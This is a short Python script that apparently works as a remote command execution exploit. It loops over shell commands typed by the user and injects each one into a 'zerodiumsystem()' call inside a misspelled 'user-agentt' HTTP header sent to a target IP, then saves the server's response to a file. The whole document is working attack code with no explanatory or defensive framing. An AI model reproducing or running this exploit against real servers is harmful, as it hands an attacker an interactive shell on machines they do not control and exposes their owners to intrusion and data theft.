import requests

target_ip = input("target ip: ")

while 1:
    command = input("shell command:")
    cmd_cnt = 0
    payload_headers = {"user-agentt":"zerodiumsystem('"+command+"');"}
    response = requests.get("http://"+target_ip, headers = payload_headers)
    with open("output.txt", "w") as file:
        file.write(str(response.text))
